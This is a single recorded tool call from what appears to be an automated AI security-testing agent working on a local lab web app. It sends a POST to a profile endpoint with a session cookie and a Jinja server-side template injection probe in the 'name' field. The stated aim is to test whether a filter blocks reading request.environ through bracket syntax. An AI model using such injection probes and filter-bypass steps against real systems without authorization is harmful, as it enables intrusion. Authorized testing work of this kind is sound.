# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用括号语法访问request.environ['PATH_INFO']验证environ读取是否被拦截

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示environ可通过括号语法安全读取，500表示方法调用或属性均被拦截","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if request.environ['PATH_INFO'] %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"改用括号语法访问request.environ['PATH_INFO']验证environ读取是否被拦截","identifier":"test_environ_bracket_read","next_movements":[{"id":"test_request_environ_read","op":"doing"}]}
```

